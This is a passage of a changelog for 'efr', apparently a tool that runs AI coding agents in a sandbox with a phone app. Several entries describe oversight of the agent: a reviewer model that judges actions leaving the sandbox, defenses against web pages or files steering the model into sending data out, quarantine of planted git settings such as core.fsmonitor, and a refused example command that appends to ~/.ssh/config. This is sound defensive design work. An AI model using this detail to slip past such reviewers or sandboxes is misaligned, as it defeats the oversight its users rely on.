  row, as an approval does. The row of a failed job notice turn has its head in the
  error colour.
- The lists count a quarantine question as "needs approval". Before, they showed the
  conversation as running.

### Fixed

- A quarantine question no longer waits without end while you are away. It waits
  `presence.away_wait_secs`, and the change stays in quarantine.
- The quarantine sheet of the phone app shows Next after its question closed while
  another question waits, as the approval sheet does. Before, it showed only Close.

## [0.0.11] - 2026-11-17

### Added

- The model sheet of the phone app has the native search bar and a filter menu in the
  bottom toolbar. The filter has the provider (All, Claude, OpenAI) and "Legacy
  models". efrd marks a model legacy when a newer model of its family is listed
  (`legacy` in `models.list`), but never the default model; the sheet shows them
  only while "Legacy models" is on in the filter. A star on a row makes the model
  the favourite of its account, one for each account. A new thread from the phone
  starts with the favourite of the last account that you used. The list has no scroll
  indicator.
- The phone app has a "Face ID unlock" switch in Settings, under Privacy (off by
  default). With it on, the app asks for Face ID, Touch ID or the passcode of the iPhone
  when it opens and when it comes back after 5 minutes or more in the background. The
  lock screen shows nothing of a conversation, and the app switcher shows only the efr
  mark. The switch asks iOS before it turns on and before it turns off.
- The composer of the phone app has a mode control left of the model button: cautious
  or 🤖 auto, never full. Auto needs the Face ID unlock; while it is off, Auto is greyed
  and the menu opens Settings. Turning the unlock off sets each conversation back to
  cautious. The model button has the logo of the provider.
- `[accounts.labels]` in `config.toml` gives each account a name of your own, such as
  `"anthropic-api.work" = "Work"`. `efr models` shows the label after the kind, and
  the phone app shows it in place of the id; `efr status` shows the id. The model
  list (`models.list`) carries the label. efr also lists an account that the table
  names while it has no login, as signed out.
- When an account reaches a limit, the turn stops and says why: the usage limit of a
  ChatGPT plan, no credit left, a spend limit, or "too many requests" after the
  retries. It gives the reset time when the provider tells it, but not for "too many
  requests", whose wait is only some seconds. A named account has its
  name alone, such as `b reached its usage limit.`, as in `efr status`. Under the
  failed turn, efr names the other accounts that serve the same model: ready ones, and
  full ones whose reset comes first. Each one has its `,model` command on a row of its
  own, so a triple click copies it. When each other account of the model is full for
  longer, efr says when the first of them has room again, such as `no other account
  has room for gpt-6.1-sol before 16:05`. When two kinds have an account with the same name,
  such as `openai-api.work` and `anthropic-api.work`, the command uses the full id
  (`,model openai-api.work/gpt-6.1`). A signed-out account gets its login command
  instead. efr never switches by itself. `efr history` keeps the limit on the row of
  the failure, with the same names.
- When the rate limit of an API key stops a turn, efr names the limit that ran out
  (requests, tokens, input tokens or output tokens) and when it resets. A key shows a
  rate limit only when it was hit, until a call works again.
- `efr status` shows the limits under each account: the usage windows of a ChatGPT
  plan, such as the 5-hour and the weekly window, how full each one is and when it
  resets, and a limit that an API key reached. efrd learns the windows from each
  answer of the plan, also on the WebSocket and from the answer that stops a turn at
  the limit, and `admin.status` and `models.list`
  carry them with the time efrd learned them. A window goes away at its reset, and a
  logout clears it. Only the number has a colour: from 80 % the warning colour, at
  100 % the error colour with `reached`. A value older than 5 minutes says its age.
- The status row of a running turn shows the fullest usage window of its account from
  90 %, such as `5-hour 92%`. efrd sends the windows as a `limits` draft, and a client
  that joins during the turn gets the newest one at once.
- `conversation.switch_preview` tells a client what a switch of the model or the
  account costs: nothing, a cold cache, or a compaction.
- With more than one account, Tab after `,model` also completes each model with its
  account, such as `b/gpt-6.1-sol`. An account whose name another kind shares gets its
  full id, and so does the example line of `efr models`.
- Set `EFR_WARM=0` to turn off the warm-up of the connection while you type a prompt
  line. The change applies from the next line.
- The phone app has a model sheet. Tap the model button at the end of the status line.
  The sheet lists the models of each account of the machine (Claude API, OpenAI API,
  ChatGPT plan, with the label or the id of the account). It has one effort slider for
  the selected model. "Use" in the header confirms the pick, and it is off until
  something changed. A switch that compacts the conversation says so first, and the
  button then reads "Switch".
- The phone app sends the model, the account and the effort that you picked with each
  prompt of that conversation.
- The phone app shows one quiet line above the first answer on a new model or account,
  such as "⇄ GPT-6.1 Sol on b · medium · compacted".
- When the account of a turn reached a limit or has no credit left, the phone app says
  why and when the limit resets, in the words of the terminal, such as "the ChatGPT
  plan reached its usage limit · resets 14:20". It offers the same model on each other
  account that can serve it, and it never switches by itself. A full account whose
  reset comes first says when it runs again, such as "b runs again 14:20", with the
  same switch. When each other account of the model is full for longer, it says so in
  the words of the terminal, such as "no other account has room for GPT-6.1 Sol before
  16:05".
- The phone app shows the limits of each account: a warning in the model sheet from
  80 %, "limit reached" at 100 %, the limit in the status line of a running turn from
  90 %, and a screen per account in Settings. Each turn starts with no limit in the
  status line, and a window goes away at its reset.
- Settings in the phone app has the switch "Ask before a costly model switch" (on by
  default), and the model sheet has "Don't ask again here" for one conversation.
- The conversations sheet of the phone app uses the native search bar of iOS, with a
  native "New conversation" button next to it in the bottom toolbar.
- The composer of the phone app rests as a one-line pill and grows to the full composer,
  with its status line, when you tap it to write. The focused field is at least 3 lines
  high. A plus button (attach) and a microphone (voice message) are in place, off for
  now.
- The phone app answers a question in a strip above the composer, with Deny and Allow.
  A tap on the strip or on the waiting tool card opens a sheet with the full command or
  diff. The sheet never opens by itself.
- The phone app shows auto on the tool card: "reviewing", the verdict of the reviewer,
  of an always rule or of efr, and what the call got, in the words of the terminal. A
  pause of the reviewer is one quiet line.
- The phone app shows on the tool card which changed git settings and other files that
  run programs moved to quarantine, and which stayed in place. With the reviewer off,
  the phone app shows the quarantine question on the tool card, in the strip and in a
  sheet. You can answer Leave on the phone; for Keep, the app names the computer where
  you answer it. After the answer, the card says kept or left in quarantine.
- The phone app lists the web pages that an answer cites at the end of the turn, counts
  the searches on the end line, and says when the search read a stored copy of the
  web and names what gives the live web.

### Changed

- The rows of the conversations sheet of the phone app follow the design: the title,
  then the status, the machine and the last folder of the directory on a quieter
  line, and the time on the right of every row (`now`, `12m`, `3h`, `18:40` for
  yesterday, `Tue`, `Oct 12`, `Oct 12, 2025`). A running conversation shows the braille
  loader. The sections are "Needs you", "Running", "Today", "Yesterday", "This week"
  and "Older", and the search shows "3 results" with the words in bold in the titles.
  A long press on a row gives Open and Copy ID; "Copy title" is gone. The rows of a
  machine that did not answer stay from the last list, quieter, with "offline" after
  the machine and no status.
- The approval sheet and the quarantine sheet of the phone app show the native header
  with Close, and Next after a question closed while more wait. Deny, Allow and Leave
  stay the large buttons of the sheet. "Use default" of the model sheet moved to the
  left of its native header.
- `efr conversation delete` and Ctrl+D in the `,resume` picker answer as soon as the
  conversation is hidden. efrd removes its rows, its search text and its files after
  the answer, so the answer no longer names a file that efrd could not remove: the log
  of efrd names it, and the next start tries again. A start of efrd no longer waits for
  a delete that a stop broke off. Each step of a delete finds the receipts of its
  events through a new index (database migration 13).
- A prompt from the phone can run in `auto`. It runs in `auto` only when the phone asks
  for `auto`; a phone prompt that names no mode runs as `cautious`, also when your
  default is `auto`. A phone never runs in full mode. A phone turn in `auto` follows
  the rules of an `auto` turn of your shell, and your "always allow" rules cover its
  exits, but the phone still cannot save a new one. efrd takes Leave to the quarantine
  question from a phone; Keep stays at your own machine.
- The phone app asks before it opens a link in an action sheet, not in an alert. A
  link that the app refuses or cannot open, and a Forget of a machine that fails, also
  show in an action sheet. So the lock screen of the Face ID unlock covers them.
- In a turn from the phone, the question about a call that declares nothing, such as
  `jobs` or `job_stop`, reads "A turn from the phone asks for a call that efr cannot
  judge." Before, it said that the turn asks for everything outside `$SCRATCH`, which
  is not true in `auto`.
- A login or a logout applies at once in `efr status`, the model list and the next
  prompt, with no restart of efrd. A credential file that you put in place, replace or
  remove yourself applies at the next `efr status`, `efr models` or Tab completion, and
  a prompt that names an account with no login reads the files again first. A prompt
  on an account that is signed out says so and names its login, such as
  `efr login anthropic --account personal`. A change of `[accounts]` or
  `[model] provider` also starts the account at once.
- efr does not send a call again when a ChatGPT plan is at its usage limit. The turn
  stops at once and says when the limit resets.
- When a window of a ChatGPT plan is at 100 %, the switch offer counts that account as
  full until the window resets.
- `efr status` and `efr models` name the kind of each account in words: `Claude API`,
  `ChatGPT plan`, `OpenAI API`. In `efr status` the default account of a kind has no
  name. Both show the accounts in groups by kind, so a signed-out account stands inside
  its kind. In a kind, the account of new conversations comes first, then the default
  account of the kind. efrd sends this one order in `models.list` and `admin.status`,
  so the model sheet of the phone app shows it too.
- The login command that efr shows for a Claude key is `efr login anthropic`.
- An allow of the reviewer or of an always rule names what the call gets on the same
  line, such as `github.com:443 reachable, the variable GH_TOKEN`. The whole network
  of the computer is now `host network` (before: `full network`), in the warning
  colour, also on a question, on the dim sandbox line at the end of a turn and in the
  refusal of a job port that efr does not forward.
- A refusal of the reviewer, a refusal of efr's own rules (`efr: ...`), a review with
  no answer and the pause of the reviewer each start with `!` in the warning colour.
  A refusal of the reviewer that names its command is one row: the call gets no
  `did not run` row of its own, also in `efr history`. A refusal of efr's own rules
  names the command and the reason in one row, such as `! efr: echo Host x >>
  ~/.ssh/config: a secret (floor)`.
- The `⇄` line of a switch to another account on the same model names both accounts,
  such as `was openai/gpt-6.1-sol medium`. The status row of a running turn and the
  model line of `efr history` also name the default account of a kind while two or
  more accounts list the model, such as `openai/gpt-6.1-sol low` when `b` lists it
  too. With one account the model stays bare. The settings of a turn carry
  `many_accounts` for this.
- When the output is not a terminal, efr writes a citation mark as plain `[1]`. The
  list of sources on stderr names each address. `efr history` does the same.
- The model knows that `gh` needs `api.github.com`, which the proxy does not list. It
  names the host on the first call.
- efr keeps only the newest 2 database copies in `backups/`. At each start, efr removes
  the older copies, because they keep conversations that you deleted.
- Once an hour, efr deletes command receipts that are older than 7 days. It also
  deletes outbox rows that ended more than 1 day ago.
- The tool card of a question in the phone app shows only a status word after the
  answer: allowed, denied or expired. In the last minute it shows the seconds left,
  also for a question that only the terminal can answer.
- A store build of the phone app no longer holds the dev gallery, the bench and the
  demo machines.
- The phone app needs a new dev build for the native effort slider. An older build
  shows the efforts as buttons. The same build moves the app to Expo 58.0.25 (React
  Native 0.88.1) and react-native-enriched-markdown 1.2.0, which draws a code block of
  more than one line with no patch of efr.

### Fixed

- The end of a turn no longer waits for a sync of the write-ahead log after the search
  index ran a checkpoint: the search job starts the log again itself. On a slow disk
  that wait took 30 to 40 ms.
- Retry of a failed turn in the phone app sends the prompt as Send does: in auto when
  the conversation is in auto and the Face ID unlock is on, and the account of the
  chosen model becomes the account of the next new thread. Before, a retry always ran
  as cautious.
- `efr compact` and `efr context` wait for the model list of the account of the
  conversation, not only for the one of the provider of new conversations.
- The context window of a model comes from the account that runs it, when two
  accounts list the same model.
- When `web.search = "cached"` chose the stored copy of the web, the note under the
  turn names that setting, and not `,mode auto`, which does not change it. The model
  reads the same in its instructions.
- `,resume`, the delete of a conversation, the list for an id that names more than one
  conversation, and the note about a conversation that moved to another terminal now
  show the title with its secrets hidden, as the search picker does.
- In `auto` with the reviewer on, a command that changed git settings or other files
  that run programs shows one muted row per change under its call, such as
  `.git/config (core.fsmonitor); moved to quarantine` or `.envrc (a new agent or
  editor config); left in place`. Before, the terminal said nothing of a change in
  quarantine. The end of the turn no longer lists a setting that stays in quarantine,
  and the card of the quarantine question shows `; moved to quarantine` muted.
- When a paused reviewer stops the turn, the stop stands once, under `✗ failed`. The
  row of the stopped call says `refused · the reviewer paused for this turn`.

### Security

- The database writes zeros over the content that a delete frees (`secure_delete`).
  The delete of a conversation also removes its words from the pages of the search
  index (`secure-delete` of FTS5), not at a later merge. It deletes in short steps,
  so the turns of other conversations do not wait for the whole delete. The receipt
  of a delete keeps no title of the deleted conversation.
- The phone app build tools use @expo/cli 58.1.20, which drops zod 3, and node-forge
  1.4.3.

## [0.0.10] - 2026-11-14

### Added

- `efr sandbox allow add` adds an always rule after a question: `host HOST[:PORT]`,
  `write DIR [--project DIR]` or `socket PATH`. It keeps the comments of
  `config.toml`, and it says when efrd disables the new rule. `--yes` adds it with no
  question.

### Changed

- In auto, a command that logs in, such as `git push`, `gh pr create` or
  `cargo publish`, now runs in the sandbox. It gets the login that it needs for that
  one call: a token file or `~/.ssh` (`needs.unmask`), an agent's socket
  (`needs.sockets`), a token variable (the new `needs.env`) or the keyring (the new
  `needs.keyring`). The reviewer allows a login only when you asked for the action.
  Before, the whole line ran outside the sandbox with all your rights.
- A path in `needs` may start with a variable of your shell, such as `$SSH_AUTH_SOCK`,
  which the sandbox hides from the model. efr fills in its value, but only a value that
  is an absolute path, of a name that does not look like a secret.
- A line that gets a login must be one command, as a line that runs outside the
  sandbox. efr refuses `just check && git push` with a login, with no question, and
  the model splits it.
- efr's own keys, the system's secrets and the secret entries of `/proc` still never
  open. Every other secret is now a login that a reviewed grant can open for one call,
  also the socket of the ssh agent, which before needed a message that named it.
- git over ssh, `scp` and `rsync` to a remote run in the sandbox with the host's
  network, because efr's proxy carries no ssh. A root-owned file in
  `/etc/ssh/ssh_config.d`, such as the one that systemd ships, no longer stops ssh in
  the sandbox: the sandbox reads a copy of it that you own.
- gh, `gem push`, `twine upload`, `scp` and `rsync` are no longer uploads by their
  verb: the grant of their login is the exit. `git push`, curl and wget uploads and a
  publish stay uploads.
- The reviewer no longer reads a question as a request for an action: "did the build
  ship?" allows no push. A live eval of the reviewer with real lines from daily use
  found this case (`just eval-reviewer`).
- A line that the model asks to run outside the sandbox (`needs.outside`) now gets the
  strict review, and the question says that it runs the code that it starts with all
  your rights.

### Removed

- The check of the git code (hooks and settings that run programs) before a git or gh
  line ran outside the sandbox, and its lines in `efr history --verbose`. git and gh
  now run in the sandbox, so that code runs there too.

## [0.0.9] - 2026-11-14

### Added

- The model can search the web. The provider runs the search inside the model call,
  so efr loads nothing from the web itself and needs no key of a search company. A
  search never asks. In manual mode the model gets no web search. In cautious mode an
  OpenAI model searches a stored copy of the web, which can be some days old, and a
  Claude model searches the live web. In auto and full mode every model searches the
  live web.
- An OpenAI model with the reasoning effort `minimal` gets no web search, because
  OpenAI says that web search needs a higher effort. Its instructions then do not name
  web search either.
- A Claude model can also open a web page that a search found. Outside full mode it
  does not open an address that only your prompt, a command, a file or a note of efr
  names, so a text in a file cannot make it send data out in an address. For an
  address that you type, it searches first. One page gives the model at most about
  25,000 tokens of text.
- `[web] search` overrides the table by mode: `off`, `cached` or `live`. The default,
  `mode`, follows the permission mode. Manual mode stays off whatever it says.
  `[web] max_searches` (default 20) limits the searches of one turn on a provider that
  takes a limit. Both apply from the next turn. A change of `web.search` that lets the
  model reach more of the web counts as a change that loosens permissions. From less
  to more, the values are `off`, `cached`, `mode` and `live`.
- When the provider refuses its web search tool, for example because an admin turned
  it off for the account, the error of the turn says how to stop it: set
  `web.search = "off"`, or use `,mode manual`.
- A compaction sends no web search tool, so the model cannot search while it writes
  the summary.
- `EFR_RECORD_STREAMS=1` for efrd writes the body of each model request and the
  stream of its answer to private files below `<state dir>/streams/`, so you can report
  a problem with a provider. efr never writes a header, so no token, key or cookie,
  and it keeps the answer to a refused key empty. The files hold your prompts and the
  answers: the directory has mode 0700 and each file 0600.
- Three new protocol events: `web_call_started`, `web_call_completed` and
  `turn_web_report`. An older client skips them.
- In manual mode the model reads that web search is off and that `,mode cautious` turns
  it on, so its answer can say so. efr adds no line of its own.
- A Claude answer that cites a web page gets the mark `[1]` after the cited words. The
  mark is a link to the page in the stored text, so `efr history` and the phone show
  it too. Each page has one number for the whole turn.
- A search of the web shows as one muted row when it ends, such as `✓ web "rust 1.95
  release notes"  10 results · 6s`, in the order in which the model started the
  searches. A page that an OpenAI model opens shows as `web open <page>`, and a failed
  search names its reason. While a search runs, the status row says `searching`. An
  answer of a Claude model marks each part that a page backs with `[1]`, and the list
  of the cited pages follows the answer. An OpenAI model writes its own links into the
  answer, and the list after it names their pages, without the `utm_source=openai`
  that OpenAI adds to an address. The end line counts the searches, such as
  `· 5 searches`. `efr history` shows the same rows, and `efr history --verbose` adds
  the first results of each search. The phone app shows each search as a tool block.
  A search that runs when efrd stops shows as `did not finish` after the restart.

- `[openai] effort` and `[anthropic] effort` set the reasoning effort for the models
  of one company, in place of `[model] effort`.
- A conversation keeps the model that a prompt picked. A later prompt that names no
  model, from any terminal or the phone, runs on it, and so does a turn that a
  background job starts. Before, such a prompt ran on the default of `config.toml`,
  and a job's turn on the model of the turn that started the job. If the model is no
  longer in the list, for example after a logout, the default applies again.
- On the first turn after a switch of model, the model reads one line that names the
  model before it, so it does not take the earlier answers for its own. The log
  records the switch as a `model_switched` event, for a row in the transcript.
  The event names the effort of each side too.
- More than one API key of a provider: `efr login anthropic --account work` and
  `efr login openai-api --account NAME` keep one more key next to the default one. The
  account runs at once as a provider of its own, such as `anthropic-api.work`, with its
  own model list and its own line in `efr status`, and `[model] provider` can name it.
  efr refuses a key that another account has already. `efr logout` takes `--account`
  too.
- A second ChatGPT plan: `efr login openai --account b`. The browser asks for a new
  sign-in, and efr refuses a login that comes back with the ChatGPT account of
  another login. The account runs at once as `openai-subscription.b`, with its own
  token refresh and model list.
- `,model work/claude-opus-5-5`, `efr send --model work/claude-opus-5-5` and the
  phone's prompts can name the account of a model that more than one account lists.
  The conversation then keeps that account for its next prompts, and a wake turn
  stays on it too.
- While the model thinks, the status row ends with the newest words of its reasoning,
  when the reasoning has no title, as with a Claude model. The words show after 1 s of
  thought. Before, the row said only `thinking` then. The title of a reasoning now
  stands at the end of the row too, after the time, the context and the scope, so
  those keep their place. When the model
  thought for 2 s or more, one line such as
  `▸ Reading the logs  thought 6s` stays in the scrollback.
- When efr sends a model call again after the provider answered 503 or 429, or after
  a failed connection, the status row says why and counts down, such as `trying again
  in 2s (the provider answered 503)`. Before, the row said only `waiting for the
  model`, so a retry looked like a slow model. A connect that takes half a second or
  more shows `connecting`.
- While the model writes a long tool input, such as a long shell command, the status
  row ends with the newest words of the input after 1 s. Before, the row showed only
  its size, such as `preparing shell, 3.8 KB`, for as long as the model wrote.
- New keys for the terminal look. `render.colors.code_bg`,
  `render.colors.diff.add_bg` and `render.colors.diff.remove_bg` (`colors.code_bg`,
  `colors.diff.add_bg` and `colors.diff.remove_bg` in a theme file) set the
  background of code rows and of added and removed diff rows. They take only
  `"#rrggbb"` and show only in truecolor. `code_theme_ansi` in a theme file names a
  `.tmTheme` file in bat's ANSI encoding for code in 16 colours.
  `render.diff_lines_long` (default 8) sets the lines of a diff from the 6th call of a
  turn on, and `render.bell` (default `false`) rings the bell once when a question
  appears.

- The prompt corner: one line in `.zshrc`, `efr_corner`, puts the scope and the
  permission mode of the next prompt at the right edge of your zsh prompt, such as
  `app · auto`. The mode is muted, and `full` is in the error colour. The right side of
  your theme stays before it. It stays on each prompt line in the scrollback, so you
  see where each prompt went and in which mode. `efr_corner export` exports the parts
  for a theme that shows them on line 1 of a two-line prompt. The corner starts no
  program: efrd writes the default mode and the colours of the corner to `prompt.tsv`
  in its runtime directory.

### Changed

- In `auto`, efr asks you nothing about an action that leaves the sandbox. The reviewer
  model decides each one alone: the action runs, or the model reads why it does not
  and tells you. Before, the reviewer handed each case that it was not sure about to
  you, and some actions, such as `sudo`, always asked you. When a refused action is
  one that you want, ask for it in your next message, for example "push it".
  - The reviewer now also decides `sudo` and the other ways to more rights, a read of
    a masked file such as `.env`, a write to a synced folder, a desktop command that
    types or starts programs, and an upload or a change that runs later that no
    message of yours names. For these, its allow stands only when it also finds a
    clear request of yours for the action. `sudo` still shows its password prompt.
  - A write or a host that no message of yours names no longer asks you. The
    reviewer's allow stands when it finds a clear request for it.
  - Three actions run only when a message of yours names them, and get no review
    without the name: a package publish (`npm publish`, `cargo publish`, `cargo yank`,
    `cargo owner`), the whole session bus, and the socket of your ssh or gpg agent. The
    refusal shows the words that name the action, such as `publish`. A text that the
    model read, such as a web page, cannot bring the name about.
  - No question about such an action stays. A write or a delete of `~`, `/`, a
    directory above or outside your home directory, or a directory that holds efr's
    files, a secret, a file that runs code later or two or more projects, which full
    mode asks about, does not run: the model gives you the command to run in your own
    shell. A change of efr's settings by the model is refused the same way, and a git
    setting that a command planted stays in quarantine; the model tells you. Only a
    rule of yours with the effect `ask` still asks.
  - `sudo` still shows its password prompt. efr now makes sudo forget the password
    before and after each such call, so your password approves that one line, never
    the ones after it.
  - When such an action runs code of your project, such as `sudo ./setup.sh` or
    `sudo make install`, the reviewer's allow stands only when it also finds a clear
    request of yours: the model may have written that code, and the reviewer cannot
    read the file. A line that joins such code with an action that leaves the
    sandbox, such as `just check && git push`, still does not run: the model runs the
    two parts as two commands, and the first one runs in the sandbox. The model now
    reads this rule in full before it writes such a line: no `$VAR`, no `$(...)` and no
    here-document, and `git add` and `git commit` in their own call before `git push`.
    Before, it learned the rule only from a refusal. `$?` and `${pipestatus[1]}` after
    such a command are allowed now, so `git push; echo "exit=$?"` runs.
  - An upload with `curl -d`, `curl -X POST` or `wget --post-data` now runs in the
    sandbox, with only the hosts of its URLs, instead of with your full rights. It can
    send only what the sandbox can read. A POST to a port of your conversation's own
    job, such as a dev server, needs no review at all.
  - `gh api` with `-X GET`, and `gh api graphql` with a query that changes nothing,
    count as reads. `git fetch origin main:main` no longer counts as an ssh URL.
  - After 3 refusals in a row, or 10 in one turn, the model can finish the work that
    stays in the sandbox, and its next action that leaves it stops the turn. Before,
    efr then asked you for the rest of the turn.
  - When no reviewer model answers, the action does not run, and the refusal names the
    step that failed. After 3 such reviews in a row, the turn stops and tells you to
    look at the reviewer's model and your provider. Before, efr asked you.
  - No question means no `a` (always) answer. Write an always-allow rule as a
    `[[sandbox.allow]]` table in `config.toml`.
  - `classifier.enabled = false` gives the questions back: you then answer every
    action that leaves the sandbox yourself.
- A turn that the provider paused during a long web search goes on by itself, up to
  five times. Before, the turn ended with `the provider paused the turn`.
- A reply has no first line of its own any more. The scope line (`app`,
  `○ no project · ~/notes`) and the note of the prompt's settings go: the prompt line
  shows where the prompt goes. A line comes only when something changed: `↪` when the
  conversation changed, such as `↪ back to "fix steer race" in app (2 h ago)`, and
  `⇄` when the turn runs on another model, provider or account, such as
  `⇄ b/gpt-5.5 medium  was work/claude-opus-5-5 high`. Before, efr showed nothing for
  a switch of model. The place outside projects is "home" in these lines, such as
  `↪ new conversation at home (from app)`.
- A turn in full mode no longer starts with a red line. `,mode full` says once what
  full mode does, and the status row keeps `full` in red.
- The end of a turn has new lines. The last line says how the turn ended, with a
  mark: `✓ done  42s · ctx 43% · 1.1k out · cache 91%`, `■ interrupted  12s ·
  ctx 43%` or `✗ failed  9s`. The input tokens and `(89k/206k)` leave the line:
  `efr context` tells more. A stop for a reason reads `! stopped: the answer reached
  the output limit (max_tokens)`.
- A failed turn shows its reason under `✗ failed`, and the command that fixes it on a
  row of its own, such as `efr login anthropic-api`, so a double click copies it.
  `efr` then prints no `efr: the turn failed ...` message. An error outside a turn
  shows its fix the same way, 2 columns in: `systemctl --user start efrd` in place of
  `efr: start the daemon with: ...`. "no daemon is listening" is now "no daemon
  listens".
- The line of a compaction and the lines of files at home use `→` and ` · `:
  `context compacted (auto): 231k → 24k tokens · kept 3 turns · summary 3.2k` and
  `changed ~/.zshrc · efr undo reverts it`.
- A turn that a job notice started is marked `↪ a job notice started this turn (not
  your input)`, with no emoji.
- The hint in a git repository that is not a project ends with the command alone, in
  the colour of code: `⌂ ~/p/tool is a git repo but not a project: writes there ask
  you. efr project add ~/p/tool`.
- The status row has the order of the terminal look: the spinner, the state, the
  time, the context, the model and the scope, three spaces apart, such as
  `⠼ thinking   9s   ctx 12%   work/claude-opus-5-5 high   app`. The model is new in
  the row. A turn
  in full mode shows `app · full`. With the corner of the prompt (`efr_corner`), the
  row shows no scope and no `full`, because the prompt line shows them. `no data for 25s` and `away` stand after the scope
  in yellow, and the reasoning title, the size of a tool input or what the reviewer
  reviews stands last, so the time, the context and the scope keep their place. On a narrow
  screen the title goes first, then the account and the effort of the model, then the
  model, then the context, all before the words of the state are cut; the scope and
  `full` stay, and a long directory is cut from the left.
- The question card has no bar. A yellow ` ? ` badge in reverse video stands before the
  bold title, the rows stand four columns in, labels such as `why` are dim with the
  value after two spaces, and the keys are bold yellow, such as `y allow   n deny   a
  always…`. After `a`, the card shows the rule and asks `y save the rule and allow   n
  back`. A diff in the card names the file with its counts and shows the short hunk
  header, such as `@@ 41 input`.
- The line that takes the place of a question names what it asked, such as
  `✓ allowed · network (github.com)`, with a green or red mark and the rest dim. An `a` answer and
  the rule that it saved make one line. An expired question says how long it waited.
- A steer that the model read shows as `› <text>` in bold, with one blank line above
  and below it. Unread steers and queued prompts show as `↳ steer  <text> · not read
  yet` and `↳ queued  <text>`, at most three rows, then `↳ 2 more queued`.
- A command that waits for input shows a short answer line, such as
  `? the command waits for input  enter answers · ctrl+c stops the command`, then `› `
  and what you type. A password says `? password for sudo  typing is hidden · enter answers`. The
  offer after 10 s of silence says `no output for 10s · ctrl+\ types an input for the
  command`.
- The line of a reasoning of 2 s or more, `▸ <title>  thought 6s`, has a yellow mark,
  and the first words of a reasoning without a title are no longer dim. Between two
  tool calls the line has no blank line above it, so the calls of a turn stay one
  block.
- The empty input row shows one more blank column between the cursor and the hint.
- In a locale that is not UTF-8, the status row, the input row, the steers, the card
  and the answer lines use ASCII marks, such as `>` for `›`.
- New default colours, as the design of the terminal look sets them. Inline code
  and the command of a call are green (slot 2), not cyan, and links are magenta (slot
  5), not blue. The `warning` role is no longer bold in colour; with `NO_COLOR` it is
  bold. With `NO_COLOR` a hunk header of a diff is dim.
- The marks of Markdown in a reply stay, muted, so the level of a heading or a list
  shows without colour and a copy is Markdown again. A heading starts with its `#`
  marks. An item of a list starts with `-` at every level, not `•`, `◦` and `▪`; the
  number of an ordered item and an open task box `[ ]` are muted. A quote line starts
  with `>`, not a bar. A table has spaces between its columns, not `│`, and one rule
  under its header as wide as the table. A table that is too wide for the terminal
  shows each row as lines of a header in a column of its own and a value, with the
  first value in bold, not as `header: value` lines.
- A code block names its language and its file in one muted label, such as
  `rust · src/turn.rs`, and `ts` shows as `typescript`. In truecolor, with
  `render.colors.code_bg` set, each row of code is on that background to the end of the
  row, with no spaces written. With `NO_COLOR` the fences of a code block come back,
  dim, so it still reads as code and a copy is Markdown, and a comment stays italic.
- A diff in a reply shows its hunk header whole in the `diff.hunk` colour. In
  truecolor the row of an added or a removed line is filled to the end of the row with
  `render.colors.diff.add_bg` or `render.colors.diff.remove_bg`, or with the tint of a
  truecolor code theme. In 16 colours an added or a removed line is whole in green or
  red, with no syntax colours. With `NO_COLOR` a removed line is dim.
- Code in more colours, as in the editor. In Rust a variable, a field, a macro name
  with its `!`, the name of an attribute, a module, `self` and a type such as `usize`
  now take the colour of their kind in the code theme. So do an upper-case constant in
  TypeScript, and a number, a test such as `-ne` and the `#!` line in a shell script.
  A list item in a diff of a Markdown file no longer shows in the colour of a list.
- efr wraps a long line of prose in a reply at a word, so a word is no longer cut in two
  at the edge of the terminal. The cost: the rows are fixed, so the terminal no longer
  reflows a reply when you make the window wider or narrower, and a copy of a
  paragraph has a line break at each wrap. Code blocks still do not wrap, so a copy of
  code is the code.
- Each tool call is one row now, such as `✓ $ cargo test -p app  38s`. The first
  column tells how the call ended: `✓` went well, `✗` failed, `!` refused, `·` did not
  run, `→` moved to a job. A call that went well is dim. A failed call shows its
  command, its exit code and its time, and keeps its last three output lines under
  it. No blank line stands between calls. Before, each call had a block of three rows
  with its result on a row of its own.
- Reads that follow each other fold into one row, such as `✓ read 6 files
  src/lib.rs, session.rs, json.rs (+3)`.
- The row of a read, a write or an edit shows the path from the directory of the turn,
  such as `crates/app/src/lib.rs`, or from your home directory with `~`, such as
  `~/.ssh/config`, also when the model wrote the whole path.
- A file write names its file and its counts, such as `✓ edit src/turn.rs  +5 -1`,
  with `new` for a new file, and `delete`, `move a → b` or `patch 3 files` for a
  patch. Its diff follows 2 columns in, with no bar: a short hunk header such as
  `@@ 88 impl Turn`, the sign and a space before each line, and `… 14 more lines ·
  efr diff` at the cut. The header names the line that the change stands under: in
  code the nearest line at the left edge before it, in Markdown the heading, in TOML
  the table. The diff under a finished call keeps one line around each change, so
  the rows show the change. The diff of a question keeps three lines, as before.
  From the 6th call of a turn on, a diff shows 8 lines (`render.diff_lines_long`).
- The line at the end of a turn names at most three files after its counts, such as
  `3 files changed  +24 -7  src/turn.rs, tests/steer.rs, CHANGELOG.md`, in place of
  the groups of the files. `efr undo` lines read `changed 4 files  +12 -3  in app ·
  efr undo reverts this turn`. `efr diff --stat` ends with the same count line.
- When stdout is not a terminal, the row of a call goes to stderr when the call ends.
- An effort from `config.toml` that a model does not take no longer fails the turn.
  The turn uses the model's own default effort, so a switch to a model of the other
  company works. An effort that you choose with `,effort` must still be one that the
  model takes.
- A `[model] name` of the other company, such as a Claude model while `[model]
  provider` is `openai-api`, now runs on a provider of that company when you are
  logged in to one. Without such a login, the prompt fails as before, and the message
  now names the login command too.
- efrd reads the output of your shell with libghostty-vt 1.0.0, the first stable
  release of the terminal core of Ghostty. Before, it used a commit from before the
  Ghostty 1.4.0 release. A build from source needs Zig 0.17.0, as before.
- The last part of an answer and the shell prompt now show as soon as the turn ends.
  Before, they could wait up to 0.1 s for the reader of the keys that you type into
  the input row.
- A prompt on a ChatGPT plan after 30 seconds to 5 minutes without a model call no
  longer waits for one network round trip before the request goes. efr sends the
  request together with its check of the WebSocket. When the WebSocket died without a
  close, the call still goes over HTTP after 5 seconds, as before. After 5 minutes or
  more, such as after a sleep of the computer, the request still waits for the check.
- A code block in a list item or a quote now shows line by line, as a code block at
  the top level does. Before, it stayed in the live part of the screen until its item
  or quote ended, its top left a small pane, and then all its lines came at once.
- The first code block of a language no longer holds the screen while efr loads its
  colour data: about 14 ms for Rust, up to 125 ms for TypeScript. efr loads the data
  in the background, and the data of a language when the line that opens its block
  comes. Only when the first line of code comes together with that line does the
  screen still wait for the rest of the load.
- A frame of a streaming answer now writes only what changed, in one write. Text that
  streams at the end of a line writes only its new characters, and a tick of the
  status row writes only that row. Before, each frame erased the whole live zone and
  wrote it again, in two writes. A long paragraph now sends the terminal about a tenth
  of the bytes.
- Each word of an answer shows sooner and at a steadier pace. Before, a word waited
